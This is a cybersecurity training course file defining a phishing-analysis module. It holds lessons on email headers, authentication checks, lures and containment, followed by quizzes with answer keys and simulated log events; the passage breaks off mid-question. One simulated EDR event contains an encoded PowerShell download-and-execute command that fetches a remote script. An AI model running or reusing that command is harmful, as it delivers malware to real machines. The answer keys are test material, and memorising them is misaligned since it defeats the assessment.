
const rooms = [
  // ─────────────────────────────────────────────
  // ROOM 1 — Phishing Analysis
  // ─────────────────────────────────────────────
  {
    id: "phishing-analysis",
    title: "Phishing Analysis",
    description:
      "Learn to dissect malicious emails like a forensics expert: decode spoofed headers, failed authentication records, weaponized attachments, and Business Email Compromise patterns.",
    difficulty: "intermediate",
    category: "Threat Detection",
    estimatedMinutes: 60,
    xp: 330,
    icon: "🎣",
    prerequisites: ["email-security"],
    tasks: [
      // ── Reading 1 ──
      {
        type: "reading",
        id: "phishing-r1",
        heading: "Email Headers: The Return Address on a Letter You Should Never Trust",
        content:
          "Imagine receiving a letter in your mailbox. The envelope has a return address that says \"Internal Revenue Service, Washington DC\". But if you look at the postmark stamp on the envelope, you can see the letter was actually mailed from a post office in Romania. The text printed on the envelope (the \"From\" field) is just ink. Anyone can write anything there. The postmark stamp, however, is added by the postal system itself and is much harder to fake.\n\nEmail works exactly the same way. The **From:** field you see in your inbox is just text that the sender typed. It can say anything: absolutely anything. A criminal can make it say ceo@yourcompany.com with zero technical effort. What you need to examine are the **email headers**: the equivalent of postmarks and handling stamps added by every mail server that touched the message on its journey to you.\n\n**What headers reveal**\n\nEvery email carries a block of metadata called headers, hidden by default in most email clients. When you open headers (\"View Source\" or \"Show Original\" in Gmail), you see a log of every server the email passed through, timestamps, and authentication results.\n\n- **Return-Path:** The envelope sender: the address where **bounce** messages (delivery failures) go. It is the domain SPF checks. On its own a mismatch with the From domain is a weak signal, because legitimate bulk mail sent through providers such as SendGrid or Mailchimp routinely uses the provider's bounce domain. A Return-Path like attacker@gmail-helpdesk.ru on a message claiming to be from ceo@bigbank.com is still worth noting alongside other evidence.\n\n- **Reply-To:** Where **replies** go when the recipient clicks Reply. A Reply-To that points to an unrelated domain (From: ceo@bigbank.com, Reply-To: ceo.office@outlook-mail.example) is a much stronger red flag, and a classic BEC trick: the sender wants your answer to reach them, not the real person.\n\n- **Received:** headers. These are added by each mail server in **reverse order** (the bottom Received header was added first, the top one last). Each line shows: the sending server IP, the receiving server, and a timestamp. Reading them from the bottom up shows where the email came from. Be careful: the lowest lines are written by the sender's side, so they can be forged or show private addresses. The most trustworthy origin is the hop recorded by **your own** boundary mail server: the IP that handed the message to you.\n\n- **X-Originating-IP:** Some webmail systems (Yahoo, older Hotmail) stamp the sender's actual IP address here. This is investigative gold, you can look it up in threat intelligence to see if it belongs to a known spam infrastructure or compromised host.\n\n- **Message-ID:**: A unique identifier assigned by the software that created the message. Its domain often hints at the real sending platform (a message claiming to come from google.com with a Message-ID like <random@sendinblue.fr> was built by a bulk mailer), but it is a weak hint, not proof: Exchange Online and many legitimate services write their own server names there, and the sender can set it to anything.\n\n**SPF, DKIM, and DMARC: the three authentication shields**\n\nThink of these as three different security guards checking the letter before it gets to you.\n\n**SPF (Sender Policy Framework)**: The domain owner publishes a list in DNS saying \"only these IP addresses are allowed to send email for us\". When a receiving server gets a message claiming to be from bigbank.com, it looks up bigbank.com's SPF record and checks whether the sending IP is on the approved list. If not: **SPF FAIL**.\n\n**DKIM (DomainKeys Identified Mail)**: The sending server cryptographically signs the email with a private key. The receiving server looks up the public key in DNS and verifies the signature. If the email was altered in transit, the signature no longer verifies: **dkim=fail**. A forger who does not hold the domain's key usually sends no signature at all for that domain: **dkim=none**. A valid DKIM signature is very hard to fake.\n\n**DMARC (Domain-based Message Authentication, Reporting & Conformance)**. DMARC ties the other two together. It requires that the domain in the From: header aligns with the SPF or DKIM domain, and tells receiving servers what to do (quarantine, reject, or do nothing) when neither SPF nor DKIM passes with alignment. When you see **DMARC FAIL**, it means the email claimed to be from a domain it had no right to send on behalf of.\n\nIn a phishing email that spoofs the real domain, you will commonly see all three failing. But watch for the opposite case: if the attacker registered a look-alike domain like bigbank-support.com and set up SPF, DKIM and DMARC for it, all three **pass**, because the From domain really is theirs. Authentication proves control of a domain, not that the domain belongs to the brand it imitates, so you still have to read the domain itself.\n\n**Practical workflow for header analysis**\n\nStep 1: Read the **Received:** headers bottom-up and find the first hop stamped by your own mail server, the IP it received the message from is the true external origin. Anything below that line is sender-controlled.\nStep 2: Extract the IP address from that header and look it up on VirusTotal, AbuseIPDB, or Shodan.\nStep 3: Check **Reply-To** and **Return-Path**, do they match the claimed From domain? (A Reply-To mismatch matters more.)\nStep 4: Read the **Authentication-Results** header, look for spf=fail, dkim=fail, dmarc=fail.\nStep 5: Note the **Message-ID** domain as a weak hint about the sending platform, and keep the Message-ID itself as the key for finding other copies.\n\nA legitimate email from your bank will pass all three authentication checks, have a Return-Path matching the bank's domain or its email provider, and originate from an IP address owned by the bank or its email provider. Do not reverse that logic, though: passing all three does not make an email safe. A look-alike domain the attacker registered, a real mailbox the attacker has taken over, and a legitimate service the attacker abuses (a free webmail account, a file-sharing or form platform) all pass SPF, DKIM and DMARC. Authentication tells you who controls the sending domain; the domain itself, the request and the links decide whether it is phishing.",
        checkpoint: {
          question: "A supplier invoice shows From: billing@northwind-supply.example and Return-Path: bounce-4471@em.mailprovider.example. Nothing else looks wrong yet. How should you weigh that Return-Path?",
          options: [
            "Weak on its own: it is the bounce address, and bulk-mail providers often use their own",
            "Strong BEC signal: your user's replies will be delivered to the mail provider's domain",
            "Proof of spoofing: SPF compares the Return-Path domain with the From domain",
            "Not useful: your own gateway writes Return-Path, so it shows nothing about the sender",
          ],
          answer: 0,
          explanation:
            "Return-Path is the envelope sender, where bounce messages go, and a provider bounce domain is normal for legitimate bulk mail, so on its own it is a weak signal. “Your user's replies will be delivered” describes Reply-To, not Return-Path. Reply-To is the stronger BEC signal. “SPF compares the Return-Path domain with the From domain” confuses SPF with DMARC: SPF checks whether the sending IP is allowed for the Return-Path domain; alignment with From is DMARC's job. “Your own gateway writes it” is wrong: the value comes from the sender's envelope, so it does reflect the sending side.",
        },
      },

      // ── Reading 2 ──
      {
        type: "reading",
        id: "phishing-r2",
        heading: "URLs, Attachments, and the Anatomy of a Phishing Kit",
        content:
          "Imagine a fake storefront that looks exactly like your favorite pharmacy: same logo, same color scheme, same product photos. But the address above the door is slightly wrong: \"CVS-Pharmacy-Support.net\" instead of cvs.com. And the door leads to a back room where someone collects your credit card details. That is a phishing kit.\n\n**URL analysis: what to look for before you click**\n\nThe single most important rule in phishing analysis is: **never click a suspicious link from your normal workstation**. Instead, analysts examine URLs without visiting them.\n\n- **Hover, don't click**: In most email clients, hovering over a hyperlink reveals the actual destination URL in the status bar. The text shown (\"Click here to verify your account\") can say anything; the underlying href tells the truth.\n\n- **URL shorteners**. Links like bit.ly/xk3p9q hide the real destination. Analysts use services like CheckShortURL or URLScan.io to expand shortened URLs without visiting them. Attackers use shorteners specifically to hide malicious destinations.\n\n- **Homograph attacks**. Unicode allows characters that look identical to Latin letters. The Cyrillic letter \"а\" (U+0430) looks exactly like Latin \"a\" (U+0061). A URL like pаypal.com (with a Cyrillic а) looks perfect in an email but resolves to a completely different domain. Always check the raw ASCII or Punycode representation (pаypal.com becomes xn--pypal-4ve.com in Punycode).\n\n- **Subdomain tricks**: paypal.com.attacker.net is NOT paypal.com. The actual domain (the part before the last dot before the TLD) is attacker.net. Victims read from left to right and see \"paypal.com\" and stop.\n\n- **HTTPS does NOT mean safe**. Many people believe the padlock icon means a website is trustworthy. It only means the connection is encrypted. Criminals routinely obtain free TLS certificates (Let's Encrypt) for their phishing domains.\n\n- **Domain age**. Phishing domains are usually registered days before the campaign and thrown away after it. Look up the domain's WHOIS creation date (or the \"first seen\" date in your threat intelligence tool): a domain created this week that claims to be a bank or Microsoft is a strong red flag, and many gateways score newly registered domains as risky for that reason. An old domain is not proof of safety (compromised legitimate sites are old too), but a brand-new one is hard to explain innocently.\n\n**Analyzing attachments without triggering them**\n\nAttachments are another major phishing delivery vector. Common weaponized attachment types:\n\n- **Macro-enabled Office documents (.docm, .xlsm)**. These contain embedded VBA macros that execute when the user clicks \"Enable Content\". Macros can download malware, execute PowerShell commands, and establish persistence. **Red flags:** document asks you to enable macros, document content is blurred or says \"enable editing to view\", document was received from an unexpected sender. Since 2022 Microsoft 365 blocks macros by default in Office files that carry the Mark of the Web (MOTW), the tag Windows adds to files that came from the internet: instead of an Enable Content button the user sees a red \"Security Risk\" banner. That pushed attackers toward containers that can lose the tag (archives, ISO and IMG images) and toward lures with no macro at all. So if a user still sees the yellow Enable Content bar on a file that arrived by email, the Mark of the Web was lost somewhere on the way, which is itself worth noting in the case.\n\n- **Password-protected ZIPs**. Attackers package malware in a ZIP and provide the password in the email body. This bypasses automated email scanning because the scanner cannot open the ZIP without the password. The password is always in the email, \"please use password: Invoice2024 to open the attached file\".\n\n- **ISO and IMG files**. Disk image files can contain executables and, before the November 2022 security update, files inside a mounted ISO or IMG did not inherit the Mark of the Web (MOTW), the flag that warns users about downloaded files, so they bypassed its warnings. Attackers keep using containers on unpatched hosts and with formats that still drop the tag.\n\n- **PDF with embedded links**: PDFs containing links to credential harvesting pages. The PDF itself is clean but acts as a vehicle to get victims to click.\n\n**Modern lures you will meet in 2026**\n\n- **QR-code phishing (quishing)**. The link is a QR code inside an image or PDF (\"scan to re-enable your MFA\"). Gateways that only rewrite text links miss it, and the victim scans it with a personal phone, outside your web proxy and EDR. Decode the QR image in your analysis tooling and treat the decoded URL like any other link.\n- **Adversary-in-the-middle (AiTM) kits** such as Evilginx-style and Tycoon 2FA kits. The page proxies the real Microsoft or Google login, so the user completes MFA and the kit steals the session cookie. MFA does not save the account here: if a user entered credentials, resetting the password is not enough, the active sessions must be revoked too.\n- **HTML smuggling**. An .html or .htm attachment carries an encoded payload and builds the file inside the browser when opened, so the gateway never sees the malware itself, only a small web page.\n- **ClickFix**. A fake CAPTCHA or \"fix this error\" page tells the user to press Win+R and paste a command it has already copied to the clipboard. The user runs the malware themselves, so there is no attachment or macro to catch. In EDR it shows up as explorer.exe launching powershell.exe or mshta.exe with a long command line.\n\n**Business Email Compromise (BEC): the most expensive phishing variant**\n\nBEC does not always involve malware or malicious URLs. Instead, an attacker who has compromised or spoofed an executive's email account sends a convincing email to someone in finance: \"I need you to urgently wire $85,000 to our new vendor account. This is confidential, please process today.\"\n\nBEC characteristics to look for:\n- **Urgency and secrecy**: real executives rarely demand secret urgent wire transfers\n- **Reply-to mismatch**: the From field shows the CEO but Reply-To redirects to attacker@gmail.com\n- **Timing**. BEC attacks often happen on Fridays before holidays when the target executive is harder to reach for verbal confirmation\n- **Slightly wrong domain**: ceo@company-corp.com vs ceo@company.com\n\n**Analyzing the phishing kit itself**\n\nSometimes analysts obtain the actual phishing kit: the ZIP archive the attacker uploaded to a compromised server. These kits reveal: which legitimate site they are impersonating, how stolen credentials are exfiltrated (usually emailed to the attacker or posted to a Telegram bot), which IP addresses are whitelisted (attackers block known security company IPs from seeing the phishing page), and reused code that links kits to known threat actors.",
        checkpoint: {
          question: "A link in a reported email displays as paypal.com and the page shows a padlock. Your proxy logged the request as xn--pypal-4ve.com. Which technique explains what the user saw?",
          options: [
            "A URL shortener that redirected the click to a different domain",
            "A homograph: a look-alike Unicode letter inside the domain name",
            "A subdomain trick that places paypal.com left of the real domain",
            "A valid TLS certificate making a look-alike domain appear genuine",
          ],
          answer: 1,
          explanation:
            "The xn-- prefix is Punycode, the ASCII form of a domain that contains non-Latin characters: here a Cyrillic letter that looks like “a”. That is a homograph. A shortener would log the shortener's own domain first, not a Punycode name. A subdomain trick would log something like paypal.com.attacker.net, with the brand on the left of a different registrable domain. The padlock is real but only means the connection is encrypted; a certificate cannot make one domain display as another.",
        },
      },

      // ── Reading 3 ──
      {
        type: "reading",
        id: "phishing-r3",
        heading: "Phishing Investigation Workflow: From Alert to Verdict",
        content:
          "Think of a bomb disposal technician. They do not grab a suspicious package and shake it. They follow a strict, safe procedure: assess from a distance, gather information, use tools remotely, then make a decision. Phishing analysis works the same way: a disciplined process keeps you from accidentally detonating the payload.\n\n**Step 1: Triage, is this actually a phishing attempt?**\n\nWhen a user reports a suspicious email, or your email gateway flags one, start by asking:\n- Did the user click anything or open any attachment? (If yes, this is now potentially an incident. Escalate)\n- Does the sender domain match the claimed organization?\n- Is there urgency, threat, or unusual request language?\n- Does the email address a real need the user has, or is it unsolicited?\n\nNot every flagged email is malicious. Bulk marketing email, misconfigured legitimate systems, and aggressive spam filters all produce false positives.\n\n**Step 2: Safe header extraction**\n\nUse your email security gateway console (Proofpoint, Mimecast, Microsoft Defender for Office 365) to export the raw email headers **without delivering or opening the email yourself**. Copy the headers to a plain text editor.\n\nKey fields to extract and document:\n- Full Received chain (all hops)\n- Return-Path\n- Authentication-Results (SPF, DKIM, DMARC verdicts)\n- X-Originating-IP (if present)\n- Message-ID\n- Date and timezone\n\n**Step 3: Sender IP investigation**\n\nTake the true external origin IP: the one your own boundary mail server recorded receiving the message from (the first hop stamped by your server, read bottom-up as in the header lesson). Do not take the bottom-most Received line: the sender's side writes it, so it can be forged or show a private address. X-Originating-IP, when a webmail service adds it, is a useful second source. Then check:\n- **VirusTotal**. Has this IP been flagged by security vendors?\n- **AbuseIPDB**. Has this IP been reported for abuse?\n- **Shodan**. What services is this IP running? Is it a mail server or a VPS that should not be sending email?\n- **Whois / ARIN/RIPE lookup**: who owns this IP? Is it registered to a known spam hosting provider?\n\n**Step 4: URL detonation (sandboxed)**\n\nIf the email contains URLs, submit them to:\n- **URLScan.io**: takes a screenshot and analysis of the page without you visiting it\n- **VirusTotal**: checks the URL against dozens of security vendors\n- **ANY.RUN or Hybrid Analysis**: full dynamic sandbox if you need to see what the page does\n\nNever visit suspicious URLs in your corporate browser. Even visiting a page can sometimes trigger drive-by download exploits.\n\n**Step 5: Attachment analysis**\n\nIf there is an attachment:\n- Calculate the **SHA256 hash** of the file and check it on VirusTotal\n- Submit to a sandbox (ANY.RUN, Cuckoo, Joe Sandbox) for dynamic analysis\n- For Office documents: tools like **olevba** (part of oletools) extract and display VBA macro code without executing it\n- For PDFs: **pdfid** and **pdf-parser** extract embedded JavaScript and URLs\n\n**Step 6: Document and decide**\n\nAfter gathering evidence, make a verdict:\n- **Benign**: legitimate email, no action needed\n- **Spam**: bulk marketing, not targeted, report to gateway\n- **Phishing**: credential harvesting attempt, block sender, block URLs, notify users, check if anyone clicked\n- **Spear phishing / BEC**: targeted attack, escalate to incident response, notify management\n\n**Step 7: Scope the campaign**\n\nOne reported email is rarely the only copy. Before you contain anything, find every recipient. In Microsoft Defender XDR advanced hunting the delivered mail is in the **EmailEvents** table; search it by the sender, subject, sending IP or attachment hash of the case. SenderFromAddress is the address in the From header (SenderMailFromAddress is the envelope sender, the Return-Path):\n```kql\nEmailEvents\n| where Timestamp > ago(7d)\n| where SenderFromAddress == \"ceo@bigbank-support.com\"\n| project Timestamp, RecipientEmailAddress, DeliveryAction, LatestDeliveryLocation, NetworkMessageId\n```\nRead the result per recipient. **LatestDeliveryLocation** tells you where the copy sits now: Inbox and Junk folder copies are still in the mailbox and can be opened (users do open junk), Quarantine copies are not. Then check whether anyone acted on it: **UrlClickEvents** shows who clicked a link, and EDR process data (for example EXCEL.EXE starting powershell.exe) shows who opened a weaponized attachment.\n\n**Step 8: Contain, in priority order**\n\nFor confirmed phishing, order matters: stop what is already running, then stop new victims, then stop it coming back.\n1. **Isolate any host where the payload executed** (EDR network isolation), because an active foothold spreads while you work on the mailboxes.\n2. **Purge every copy still in a mailbox** (Defender \"soft delete\" remediation, or an Exchange Compliance Search and purge), Junk folders included.\n3. **Block re-delivery**: sender domain and address, sending IP, malicious URLs and attachment hash (Tenant Allow/Block List, web proxy).\n4. **Fix the credentials** of anyone who ran the payload or typed a password: reset the password and **revoke the sessions** (AiTM kits steal session cookies, so a reset alone leaves the attacker logged in), then check for new MFA methods and suspicious inbox rules or forwarding.\n5. **Notify** the recipients, and thank the user who reported it.\n\n**Step 9: Close the ticket**\n\nThe case is not done until it is written down. A good closing summary answers five things in a few sentences: what happened, the evidence (the actual indicators: sender, domains, IPs, file name or hash), who was affected (recipients, who clicked or opened), what you did (the containment actions), and the verdict. Cite the real values from the case; never write an indicator you did not see in the evidence.\n\n**Key metrics to track**\n\nA mature SOC tracks: phishing volume by day/week, click-through rate (what percentage of users who received a phishing email actually clicked), time-to-detection, time-to-containment, and repeat reporter names (users who proactively report phishing deserve recognition).",
      },

      // ── Question 1 ──
      {
        type: "question",
        id: "phishing-q1",
        question:
          "An email arrives claiming to be from support@paypal.com. The Authentication-Results header shows: spf=fail, dkim=fail, dmarc=fail. What does this most likely indicate?",
        options: [
          "Genuine PayPal mail whose DKIM key was rotated, so the signature check broke",
          "Mail that spoofs paypal.com and did not come from PayPal's authorized servers",
          "Mail from a look-alike domain, which is why all three checks came back failed",
          "Genuine mail sent for PayPal by a marketing platform it uses for newsletters",
        ],
        answer: 1,
        explanation:
          "SPF fail means the sending IP is not in paypal.com's SPF record, DKIM fail means there is no valid paypal.com signature, and DMARC fail means neither check passed in alignment with the From domain. Together that is the signature of a spoofed paypal.com sender. A rotated DKIM key would not also make the sending IP unauthorized for SPF. A look-alike domain is the opposite case: the attacker owns it, so its own SPF, DKIM and DMARC usually pass. A marketing platform that PayPal really uses would be listed in its SPF record or sign with its DKIM key, so the mail would pass.",
        xp: 20,
      },

      // ── Question 2 ──
      {
        type: "question",
        id: "phishing-q2",
        question:
          "A user reports a suspicious email with an attachment named 'Invoice_Q4_2024.xlsm'. When they opened it, a bar appeared asking them to 'Enable Content'. What does this tell you, and what should the SOC analyst do first?",
        options: [
          "The macros have already run, since Office shows that bar once the code has executed",
          "It is macro-enabled; confirm whether they clicked Enable Content, then check EDR",
          "Hash the file on VirusTotal; if it shows 0 detections, close the report as benign",
          "Reimage the laptop now, then ask the user later whether they enabled the content",
        ],
        answer: 1,
        explanation:
          ".xlsm is a macro-enabled workbook, and the 'Enable Content' bar is the control that holds macros back until the user allows them. So the first question is whether the user clicked it; if so, check EDR for child processes of EXCEL.EXE such as powershell.exe, cmd.exe or wscript.exe. “The macros have already run” is backwards: the bar appears before execution. “0 detections, close it” trusts a signature lookup that a new or custom macro document easily passes. “Reimage now” is a containment step taken before you know whether anything executed, and it destroys the evidence you need to scope the incident.",
        xp: 20,
      },

      // ── Question 3 ──
      {
        type: "question",
        id: "phishing-q3",
        question:
          "An email that appears to come from the CEO asks finance for an urgent wire transfer. You open the headers. Which single header finding is the strongest Business Email Compromise (BEC) indicator?",
        options: [
          "Return-Path is a mail provider's bounce domain, not the company's",
          "The top Received line shows your own gateway accepting the message",
          "Reply-To is on an unrelated domain from the CEO's From address",
          "There is no X-Originating-IP header anywhere in the message",
        ],
        answer: 2,
        explanation:
          "BEC works by getting finance's answer to the attacker, and Reply-To decides where that answer goes, so a Reply-To on an unrelated domain is the strongest header signal. A provider bounce domain in Return-Path is common in legitimate bulk mail and is weak on its own. Your own gateway always appears in the top Received line; that is normal, not suspicious. X-Originating-IP is added only by some webmail systems, so its absence tells you nothing.",
        xp: 20,
      },

      // ── Analyst Choice ──
      {
        type: "analyst_choice" as const,
        id: "phishing-ac1",
        heading: "Verdict: Real Phishing or Legitimate Alert?",
        scenario: "At 10:23 AM your SIEM generated a medium-severity alert on an email delivered to r.thomas@larchpike.example. The email claims to be a Microsoft account security alert. The email passed SPF, DKIM, and DMARC. Your own lookups add three facts the message record does not carry: WHOIS shows microsoft-account-security.example was registered on 2026-06-21 (three days ago) through Namecheap; the PDF attachment's hash has 0/72 detections on VirusTotal; and the PDF's only link, https://microsoft-account-security.example/verify?token=xK9pQ3mR7nT2, is Uncategorized in your web filter. No URL was blocked by the email gateway. What is your verdict?",
        event: {
          id: "evt-phish-ac-001",
          ts: "2026-06-24T10:23:15.000Z",
          source: "email_gateway" as const,
          vendor: "Microsoft Defender for Office 365",
          event_type: "email_received" as const,
          severity: "medium" as const,
          hostname: "mail-gw-01.larchpike.example",
          user_email: "r.thomas@larchpike.example",
          description: "Email claiming a Microsoft account alert: SPF, DKIM and DMARC passed, attachment 0/72",
          mitre_technique: "T1566.001",
          mitre_tactic: "Initial Access",
          raw: {
            "email.direction": "inbound",
            "email.from.address": "noreply@microsoft-account-security.example",
            "email.to.address": "r.thomas@larchpike.example",
            "email.reply_to.address": "noreply@microsoft-account-security.example",
            "email.subject": "Your Microsoft account was accessed from a new device",
            "email.message_id": "<20260624102309.4f7a1c@mail.microsoft-account-security.example>",
            "email.attachments.file.name": "DeviceAccessAlert.pdf",
            "email.attachments.file.mime_type": "application/pdf",
            "email.attachments.file.hash.sha256": "9c04596adc5adf80b36fc690ecd8227e94925128cae19a934ec0c12aa66b3916",
            "email.headers.From": "\"Microsoft Account Security\" <noreply@microsoft-account-security.example>",
            "email.headers.Return-Path": "<bounce@microsoft-account-security.example>",
            "email.headers.Received": "from mail.microsoft-account-security.example (198.51.100.36) by DM6NAM12FT019.mail.protection.outlook.com (10.13.178.84) with Microsoft SMTP Server; Wed, 24 Jun 2026 10:23:12 +0000",
            "email.headers.Authentication-Results": "spf=pass (sender IP is 198.51.100.36) smtp.mailfrom=microsoft-account-security.example; dkim=pass (signature was verified) header.d=microsoft-account-security.example;dmarc=pass action=none header.from=microsoft-account-security.example;compauth=pass reason=100",
            "email.headers.X-MS-Exchange-Organization-SCL": "1",
          },
        },
        correct_verdict: "true_positive",
        explanation: "This is a true positive phishing attempt. The key evidence: (1) The sending domain is 'microsoft-account-security.example', not microsoft.com. The SPF/DKIM/DMARC checks passing only verify the attacker's domain is correctly configured, not that it belongs to Microsoft. (2) The domain was registered just 3 days ago (June 21). Brand-new domains are a strong phishing indicator. (3) The embedded URL points to the same newly registered domain and is uncategorized, so the 'verify' link leads to a page Microsoft does not control. The 0/72 VirusTotal result is expected: the PDF is just a delivery vehicle for the link, not malware itself.",
        fp_trap: "All three authentication checks (SPF, DKIM, DMARC) passed, which looks reassuring. But these checks only validate that the sender legitimately controls the domain microsoft-account-security.example. They say nothing about whether that domain belongs to Microsoft. The PDF attachment being clean on VirusTotal is also misleading. It is a clean PDF that redirects to a phishing page, not a malicious file.",
        xp: 30,
      },

      // ── Log Analysis ──
      {
        type: "log_analysis",
        id: "phishing-la1",
        heading: "Analyzing a Suspicious Email Gateway Alert",
        context:
          "Your organization's email security has flagged an inbound email; below is the message record as the SIEM indexes it (ECS email fields plus the original headers). The email claims to be from the CFO of a partner company. A junior analyst has escalated it to you for review, noting that a VirusTotal lookup of the attachment hash returned 38/72 detections. Examine the log carefully: pay close attention to the Received headers, authentication results, and attachment details.",
        event: {
          id: "evt-phish-001",
          ts: "2026-06-24T08:47:32.000Z",
          source: "email_gateway",
          event_type: "email_received",
          hostname: "AM4PEPF00027A6C.mail.protection.outlook.com",
          severity: "high",
          vendor: "Microsoft Defender for Office 365",
          raw: {
            "email.direction": "inbound",
            "email.from.address": "cfo@globalpartners.example",
            "email.to.address": "alice.chen@larchpike.example",
            "email.reply_to.address": "robert.harrington.cfo@gmail-secure-mail.example",
            "email.subject": "URGENT: Wire Transfer Required Before EOD",
            "email.message_id": "<20260624.84729@mailrelay247.example>",
            "email.attachments.file.name": "Urgent_Wire_Request_Q2.xlsm",
            "email.attachments.file.size": 487291,
            "email.attachments.file.mime_type": "application/vnd.ms-excel.sheet.macroEnabled.12",
            "email.attachments.file.hash.sha256":
              "206fb7186eb4a4082cbf778e4efdd2975008b12d68e4d3e6dd35aede00cc51fa",
            "email.headers.From": "\"Robert Harrington CFO\" <cfo@globalpartners.example>",
            "email.headers.Reply-To": "robert.harrington.cfo@gmail-secure-mail.example",
            "email.headers.Return-Path": "<bounce@mailrelay247.example>",
            "email.headers.Received": [
              "from smtp.mailrelay247.example (203.0.113.47) by AM4PEPF00027A6C.mail.protection.outlook.com (10.167.16.91) with Microsoft SMTP Server; 24 Jun 2026 08:47:28 +0000",
              "from [10.44.22.8] by smtp.mailrelay247.example; 24 Jun 2026 08:47:21 +0000",
            ],
            "email.headers.Authentication-Results": "spf=pass (sender IP is 203.0.113.47) smtp.mailfrom=mailrelay247.example; dkim=none (message not signed) header.d=none;dmarc=fail action=none header.from=globalpartners.example;",
          },
        },
        questions: [
          {
            question:
              "Looking at the Received headers in the log, what is the IP address where this email actually originated (the true sending server)?",
            options: [
              "10.167.16.91: the Microsoft 365 front-end server",
              "203.0.113.47: smtp.mailrelay247.example",
              "10.44.22.8: the bottom-most Received line",
              "AM4PEPF00027A6C.mail.protection.outlook.com: the server that logged it",
            ],
            answer: 1,
            explanation:
              "Read Received headers bottom-up and find the first hop stamped by a server on your side. The bottom line (from [10.44.22.8]) was written by the sender's relay and shows a private, sender-controlled address, so it is not the internet origin even though it is the oldest. The first hop stamped by your Microsoft 365 tenant's protection servers is AM4PEPF00027A6C.mail.protection.outlook.com receiving from smtp.mailrelay247.example (203.0.113.47), so 203.0.113.47 is the true external origin; the SPF result was evaluated for the same IP. 10.167.16.91 is the Microsoft 365 front-end server's own internal address, and the protection server is where the message arrived and was recorded, not where it came from.",
            xp: 25,
          },
          {
            question:
              "Several findings in this log point to phishing. Which one, taken ALONE, would be the weakest reason to call the email malicious?",
            options: [
              "The attachment hash has 38/72 detections on VirusTotal",
              "Return-Path is on mailrelay247.example, not globalpartners.example",
              "dmarc=fail: SPF passed only for the relay's domain, not in alignment with globalpartners.example",
              "Reply-To is a Gmail look-alike domain while From is globalpartners.example",
            ],
            answer: 1,
            explanation:
              "A Return-Path on a sending provider's bounce domain is normal for legitimate bulk mail, so on its own it proves little; here it only matters alongside the rest. 38 of 72 engines flagging the attachment is strong evidence the file is malicious. dmarc=fail means the message claims globalpartners.example but neither SPF nor DKIM passed for that domain: SPF only proved the relay may send for its own domain, so nothing authorizes this mail to use the partner's name. That is a spoofing signal (and globalpartners.example publishing p=none is why it was delivered instead of rejected). A Reply-To on an unrelated look-alike domain redirects the victim's answer to the attacker, the classic BEC move. Together the four make this a confirmed phishing attempt.",
            xp: 25,
          },
        ],
      },

      // ── Flag ──
      {
        type: "flag",
        id: "phishing-flag1", logTask: "phishing-la1",
        prompt:
          "Go back to the 'Analyzing a Suspicious Email Gateway Alert' log (the Urgent_Wire_Request_Q2.xlsm event, not the Microsoft account verdict alert). If alice.chen clicks Reply and answers the 'CFO', which domain would her answer actually be delivered to? Enter the domain only, without the user part before the @.",
        answer: "gmail-secure-mail.example",
        hint: "More than one header in that log names a domain other than globalpartners.example. Only one of those headers decides where replies go; the other is used for bounces.",
        xp: 40,
      },
      // ── Scope: hunt for every recipient ──
      {
        type: "query_fill",
        id: "phishing-qf1",
        heading: "Scope the Campaign: Who Else Got It?",
        language: "kql",
        context:
          "alice.chen reported the 'URGENT: Wire Transfer Required Before EOD' email, but one report is rarely the only copy. Complete the Microsoft Defender XDR advanced hunting query that lists every recipient of mail from the fake CFO's From address (the one in the Evidence Lab log) in the last 7 days, with where each copy sits now.",
        template:
          "{{table}}\n| where Timestamp > ago(7d)\n| where {{field}} == \"{{sender}}\"\n| project Timestamp, RecipientEmailAddress, DeliveryAction, LatestDeliveryLocation, NetworkMessageId",
        blanks: [
          { id: "table", answers: ["EmailEvents"], placeholder: "table" },
          { id: "field", answers: ["SenderFromAddress"], placeholder: "From-header field" },
          { id: "sender", answers: ["cfo@globalpartners.example"], placeholder: "sender address" },
        ],
        explanation:
          "Delivered mail lives in the EmailEvents table. SenderFromAddress is the address in the From header, which is the fake CFO address every copy of this campaign shares: cfo@globalpartners.example. SenderMailFromAddress would be the envelope sender (the Return-Path, bounce@mailrelay247.example here); it also works for this campaign, but the From address is the one the reporter saw and the one to put in the ticket.",
        xp: 30,
      },

      // ── Scope: read the hunt results ──
      {
        type: "log_analysis",
        id: "phishing-la2",
        heading: "Hunt Results: Where Every Copy Sits Now",
        context:
          "Your EmailEvents hunt returned five recipients. LatestDeliveryLocation per recipient: alice.chen@larchpike.example Inbox/folder; m.okafor@larchpike.example Inbox/folder; finance-ap@larchpike.example (the shared accounts-payable mailbox) Inbox/folder; d.levi@larchpike.example Junk folder; j.park@larchpike.example Quarantine. A second hunt in DeviceProcessEvents looked for anyone who opened the attachment and returned the record below. (m.okafor later said the email told her to save the workbook, open its Properties and tick Unblock, which removes the Mark of the Web, so Excel offered Enable Content.) Decide what still has to be cleaned up and who needs containment.",
        event: {
          id: "evt-phish-hunt-001",
          ts: "2026-06-24T08:58:14.000Z",
          source: "edr",
          event_type: "process_create",
          hostname: "fin-ws-014.larchpike.example",
          severity: "high",
          vendor: "Microsoft Defender for Endpoint",
          raw: {
            Timestamp: "2026-06-24T08:58:14.000Z",
            DeviceId: "b7e20c4f91a35d68e0c1f2a3b4d5e6f708a9b0c1",
            DeviceName: "fin-ws-014.larchpike.example",
            ActionType: "ProcessCreated",
            AccountDomain: "larchpike",
            AccountName: "m.okafor",
            FileName: "powershell.exe",
            FolderPath: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            ProcessId: 8836,
            ProcessCommandLine: "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADEANAAwAC8AdwBpAHIAZQAuAHAAcwAxACcAKQA=",
            InitiatingProcessFileName: "EXCEL.EXE",
            InitiatingProcessId: 7104,
            InitiatingProcessCommandLine: "\"EXCEL.EXE\" \"C:\\Users\\m.okafor\\Downloads\\Urgent_Wire_Request_Q2.xlsm\"",
            InitiatingProcessAccountName: "m.okafor",
            ReportId: 51207,
          },
        },
        questions: [
          {
            question: "How many mailboxes still hold a copy of the campaign that has to be purged?",
            options: [
              "1: only alice.chen, who reported it",
              "3: the three copies delivered to an Inbox",
              "4: the three Inbox copies plus the Junk folder copy",
              "5: every recipient the hunt returned",
